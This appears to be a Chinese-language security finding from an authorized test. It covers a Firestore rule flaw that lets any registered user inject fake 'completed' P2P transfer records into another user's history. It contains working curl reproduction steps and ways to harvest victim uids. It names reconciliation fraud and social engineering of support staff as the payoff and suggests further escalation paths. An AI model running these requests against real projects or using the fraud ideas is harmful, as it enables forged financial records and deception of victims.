# Firestore `transfers` create 规则只校验 senderUid → 向任意用户账单注入「已完成」P2P 转账流水

同族条目（同一项目、同一根因「Firestore 规则缺字段级校验」，但**集合与暴露面不同，勿混用**）：
- `withdrawals` create 不校验 status → 自建 approved/paid 提现单（自审批）
- `withdrawals` create 只插 pending → 绕过 requestWithdrawal 云函数余额校验
- PATCH 自己 `users/{uid}` 自增 balance / 自过 KYC
- `system_notifications` 只校验登录态 → 跨用户读取

本条是**第四个面**：`transfers`（P2P 转账流水），缺口不在 status 审批，而在 create 时**完全不校验 recipientUid 与金额**，可以把自己的「付款」直接记到别人头上、并以 `completed` 状态出现在受害者的流水列表中。

## 一、前置条件
1. 目标前端可取 Firebase Web 配置（`/__/firebase/init.json`、`init.js` 或主 bundle 的 `firebaseConfig`）→ `projectId` + `apiKey`。apiKey 是公开的，复现时现取，不要落库存原值。
2. 项目开放 Email/Password 自助注册（`accounts:signUp` 不返回 `OPERATION_NOT_ALLOWED` / `ADMIN_ONLY_OPERATION`），注册后 `role=client`，无需任何管理员权限。
3. 已知受害者 uid。常见来源：同项目其它集合的访问控制验证读（如 `system_notifications` 的 `targetUserId` 字段可批量拿到全站 uid），或从 `users` 集合的 list 权限泄漏里取。
4. 已确认前端 `/assets → Transfers` 页的查询形状（bundle 内 grep 转账历史函数）：通常是
   `from("transfers").where("senderUid","==",uid)` 与 `from("transfers").where("recipientUid","==",uid)` 两条，按 `createdAt desc` 排序。
   字段名必须与这里一致，否则写进去的文档不会被页面渲染。

## 二、复现
```bash
PID='<projectId>'; KEY='<web apiKey>'
BASE="https://firestore.googleapis.com/v1/projects/$PID/databases/(default)/documents"

# 1) 两个普通账号：B = 验证者（写入方），A = 受害者（回读方）
#    返回 200 {"localId":"<UID>","idToken":"<IDT>"}
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<B_mail>","password":"<pw>","returnSecureToken":true}'
curl -sS "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$KEY" \
  -H 'Content-Type: application/json' \
  -d '{"email":"<A_mail>","password":"<pw>","returnSecureToken":true}'
B_UID='<B.localId>'; B_IDT='<B.idToken>'
A_UID='<A.localId>'; A_IDT='<A.idToken>'

# 2) 核心：B 以自己的身份，造一条 recipientUid=A、金额 999、状态 completed 的流水
DOCID="inject$(date +%s)"
curl -sS -X POST "$BASE/transfers?documentId=$DOCID" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{
    \"senderUid\":{\"stringValue\":\"$B_UID\"},
    \"senderEmail\":{\"stringValue\":\"<B_mail>\"},
    \"senderName\":{\"stringValue\":\"QA-FAKE-B-to-A\"},
    \"recipientUid\":{\"stringValue\":\"$A_UID\"},
    \"recipientEmail\":{\"stringValue\":\"<A_mail>\"},
    \"recipientName\":{\"stringValue\":\"QA A\"},
    \"amount\":{\"doubleValue\":999},
    \"currency\":{\"stringValue\":\"USDT\"},
    \"status\":{\"stringValue\":\"completed\"},
    \"createdAt\":{\"timestampValue\":\"2026-01-01T00:00:00.000Z\"}}}"
# 判据：HTTP 200，回包 name = .../documents/transfers/<DOCID>，createTime 为当前时刻，
#       fields.status 原样 "completed"、amount 原样（未被服务端归一化成 pending/failed）

# 3) 受害者视角：A 用自己的 idToken 查 recipientUid==自己（页面 /assets→Transfers 的同一条查询）
curl -sS -X POST "$BASE:runQuery" \
  -H "Authorization: Bearer $A_IDT" -H 'Content-Type: application/json' \
  -d "{\"structuredQuery\":{\"from\":[{\"collectionId\":\"transfers\"}],
    \"where\":{\"fieldFilter\":{\"field\":{\"fieldPath\":\"recipientUid\"},
      \"op\":\"EQUAL\",\"value\":{\"stringValue\":\"$A_UID\"}}},\"limit\":30}}"
# 判据：HTTP 200，返回数组里含 <DOCID>，amount / status completed 原样

# 4) 单文档回读（A 和 B 都应 200）
curl -sS "$BASE/transfers/$DOCID" -H "Authorization: Bearer $A_IDT"
curl -sS "$BASE/transfers/$DOCID" -H "Authorization: Bearer $B_IDT"

# 5) 对照组一：B 冒名以 senderUid=A 写入 → 403 PERMISSION_DENIED
curl -sS -o /dev/null -w '%{http_code}\n' -X POST "$BASE/transfers?documentId=imp$(date +%s)" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{\"senderUid\":{\"stringValue\":\"$A_UID\"},
       \"recipientUid\":{\"stringValue\":\"$B_UID\"},
       \"amount\":{\"doubleValue\":1},\"status\":{\"stringValue\":\"completed\"}}}"
# 期望 403 —— 证明规则存在，且只卡了 senderUid

# 6) 对照组二：B 向 messages 集合写一条 user_id=A 的文档 → 期望 403
#    证明「同应用内其它集合写侧是按 auth.uid 隔离的」，transfers 是单集合规则漏配而非整体无鉴权
curl -sS -o /dev/null -w '%{http_code}\n' -X POST "$BASE/messages" \
  -H "Authorization: Bearer $B_IDT" -H 'Content-Type: application/json' \
  -d "{\"fields\":{\"user_id\":{\"stringValue\":\"$A_UID\"},
       \"text\":{\"stringValue\":\"probe\"}}}"

# 7) 资金面边界：注入前后各读一次双方余额
curl -sS "$BASE/users/$A_UID" -H "Authorization: Bearer $A_IDT"
curl -sS "$BASE/users/$B_UID" -H "Authorization: Bearer $B_IDT"
# 期望：balance 前后完全一致（本例均为 100），无任何入账/出款
```

## 三、判据
- **写入成立**：create 返 200，`name` 带新 DOCID，且回包 `fields.status == "completed"`、`amount` 原样保留。若被服务端改成 `pending`，本面不成立。
- **跨用户可见成立**（本条核心）：用**受害者 A 自己的 idToken** 执行 `runQuery where recipientUid==A.uid` 或 `GET /transfers/<DOCID>` 能取到该文档。这是「A 能看见、且是页面同一条查询」的直接证据，不是仅凭验证者回显。
- **缺口定位**：同集合 `senderUid=<他人 uid>` → 403；`DELETE` 自己文档 → 403；同应用 `messages` 集合跨用户写 → 403。说明规则里明确写了 `senderUid == request.auth.uid`，缺口精确落在「未校验 recipientUid / amount / status」，属单集合漏配而非全局无鉴权。
- **定级依据**：注入前后 `users/{uid}.balance` 不变 ⇒ 无服务端记账，影响限于对账凭证/流水列表的数据完整性（可被用于欺诈、社工客服）。

## 四、边界（本条最值钱的负向结论）
伪造 `status="completed"` 的转账流水 **不等于钱能出**，也不等于资金被凭空记入：
1. 注入后双方 `users` 文档的 `balance` 均未变化（实测 100 → 100），`points/assets` 也未变；
2. 未观察到任何 Firestore onWrite 触发器、Cloud Functions 或后端口令把 `transfers` 文档转成余额变更；
3. 因而可复用的变现路径是**社会工程/对账欺诈**（拿这条「已完成到账」记录去找客服/对方主张已付款），而不是直接提现。

要继续往「钱能出」推进，下一步应查：`payments`/`deposits` 集合的 create 权限是否同样缺金额校验、是否存在未在前端暴露但可猜名的 `onCall` 入账函数、或运营后台是否直接以 `transfers` 记录作为放行依据。

## 五、失败时的常见原因
| 现象 | 原因 |
|---|---|
| create 403 PERMISSION_DENIED | create 规则已加字段白名单；或 `senderUid` 与 `request.auth.uid` 不一致（最常见：直接抄了别人的 uid 当 sender） |
| 200 但 `status` 变 pending/failed | 服务端有归一化或触发器等兜底，本面不成立 |
| 200 但受害者 `runQuery` 查不到 | 字段名与页面查询不一致（先从 bundle 里 grep 转账历史查询函数，核对是 `recipientUid` 还是 `toUid`/`receiverId`）；或排序字段 `createdAt` 类型不对导致前端过滤掉 |
| 400 INVALID_ARGUMENT | 类型写错：金额用 `doubleValue`/`integerValue`，时间用 `timestampValue`（RFC3339），布尔 `booleanValue` |
| 404 NOT_FOUND | 路径漏 `databases/(default)`（括号必须保留）或集合名拼错（`transfers` 非 `transfer`） |
| GET 文档 403 | 单文档读规则比 list 严；此时以 `runQuery` 结果为准，别把 GET 403 误判为「读不到」 |
| signUp OPERATION_NOT_ALLOWED | 注册已关；改用正常注册页人工注册后从浏览器 `localStorage` 的 `firebase:authUser` 取 idToken |
| 无法得知受害者 uid | 先用同项目其它访问控制验证读接口拉 uid 列表（如 `system_notifications.targetUserId`），不要编造 |

## 六、清洗与合规
create 会在生产 `transfers` 集合留下真实文档。规则不允许删除（DELETE → 403），**必须**把 DOCID 清单交甲方，由后台或控制台清理，并在报告中说明这是一条伪造对账凭证、不含真实资金。不要为演示反复制造记录，也别把受害者账号的真实邮箱/姓名写进报告正文。

## 七、验证记录（两轮独立复现，同一根因）
- 第一轮（finding#234，2026-11-10T03:04:48Z）：B 注入 recipientUid=A、amount=99999.99、completed → 200；A runQuery 200 可见；A/B GET 200；冒名 sender 403、DELETE 403；双方 balance 100 不变。
- 第二轮（finding#237，2026-11-10T03:10-03:12Z）：B 注入 amount=999、status=completed 指向 A → 200（文档 id 形如 `YyM5XYxXgYTMA5O6J6LH` / `hnECOJZtVL5vZWS9HRbV`）；A 用自身 token 执行 UI 同款 runQuery（recipientUid==A）→ 200 读到该伪造单；A 的 `users` 文档 balance 注入前后均 100；新增对照：B 向 `messages` 写 `user_id=A` 的文档 → 403 PERMISSION_DENIED。